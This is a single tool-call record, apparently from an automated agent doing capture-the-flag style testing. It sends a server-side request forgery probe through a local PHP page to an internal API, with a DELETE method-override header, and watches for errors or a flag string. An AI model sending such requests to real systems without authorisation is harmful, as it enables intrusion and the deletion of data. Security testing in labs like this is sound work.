# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试PUT/DELETE/PATCH方法及JSON数组参数对内部API的影响

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 观察响应是否包含异常错误、调试信息或flag字符串","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"X-HTTP-Method-Override: DELETE\nContent-Type: application/json","https":"auto","method":"POST","post-params":"url=http://127.0.0.1:4455/sku_transfer","redirect-times":3,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"human_readable_thought":"测试PUT/DELETE/PATCH方法及JSON数组参数对内部API的影响","identifier":"ssrf_internal_api_method_fuzz","next_movements":[]}
```

